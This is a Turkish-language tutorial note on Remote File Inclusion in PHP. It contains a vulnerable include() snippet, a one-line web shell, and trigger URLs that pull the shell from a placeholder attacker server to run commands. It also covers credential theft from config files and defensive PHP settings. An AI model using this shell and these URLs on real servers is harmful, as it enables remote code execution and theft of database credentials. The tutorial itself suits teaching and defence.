# Remote File Inclusion (RFI)

## Nedir?
Saldırganın, **uzaktaki bir sunucudan dosya dahil ettirerek** hedef sunucuda zararlı kod çalıştırmasını sağlayan zafiyet. Genellikle PHP gibi dinamik dillerde görülür.

## Nasıl Çalışır?

```php
<?php
    $file = $_GET['page'];
    include($file);
?>
```

```
https://example.com/index.php?page=https://<attacker-server>/shell.txt
```

Uygulama `shell.txt` dosyasını uzaktaki sunucudan dahil eder ve **çalıştırır**.

## LFI ile Farkları

| | LFI | RFI |
|---|---|---|
| **Dosya konumu** | Hedef sunucu | Saldırganın sunucusu |
| **Saldırı yöntemi** | Yerel dosya yollarını manipüle etme (config, parola dosyaları) | Uzak sunucudan kod dahil edip çalıştırma |
| **Gereksinim** | Sunucunun iç dosya yollarını bilmek yeterli | `allow_url_include` ve `allow_url_fopen` açık olmalı |
| **Korunma** | Girdi doğrulama, yol sabitleme, doğru izinler | `allow_url_include`/`allow_url_fopen` kapatma + girdi doğrulama |

> `allow_url_include`, PHP 5.2'den beri **varsayılan olarak kapalı** — bu yüzden RFI günümüzde LFI'ye göre çok daha nadir görülür.

## Temel RFI Saldırısı

**1. Web kabuğu hazırlama** (`shell.txt`):
```php
<?php system($_GET['cmd']); ?>
```

**Neden `.txt` uzantısı?** Dosya `.php` olsaydı, saldırganın **kendi sunucusu** kodu çalıştırır ve hedef sunucuya kod değil yalnızca çıktısı giderdi. `.txt` ile dosya hedef sunucuya metin olarak gelir, orada `include` tarafından PHP kodu olarak yorumlanıp çalıştırılır.

**2. Tetikleme:**
```
https://example.com/index.php?page=https://<attacker-server>/shell.txt&cmd=id
```
`cmd` parametresindeki komut (`id`) hedef sunucuda çalışır.

## Diğer Senaryolar

- **Zararlı kod enjeksiyonu:** Web kabuğu dahil edilerek sunucunun tam kontrolü ele geçirilebilir.
- **Kimlik bilgilerini çalma:** Dahil edilen kabuk üzerinden `config.php` gibi dosyalar okunarak veritabanı kullanıcı adı/parolası ele geçirilebilir.
  - *Karşılaştırma:* LFI'de aynı dosya `php://filter` ile (kodu çalıştırmadan) okunurdu; RFI'de ise kabuk zaten kod çalıştırabildiği için dosyayı doğrudan `cat`/`system` gibi komutlarla okumak yeterlidir.

## Ek notlar (kaynak metinde yok)
- `allow_url_fopen` varsayılan olarak **açıktır** (PHP'nin genel dosya erişim fonksiyonları için gerekli); asıl RFI'yi engelleyen ayar `allow_url_include`'dur.
- `allow_url_include` kapalıyken bile, uygulama `file_get_contents()` + `eval()` gibi bir kombinasyon kullanıyorsa RFI benzeri bir etki yine mümkün olabilir — yani tek bir ayarı kapatmak garanti değildir, kod akışının bütünü önemlidir.
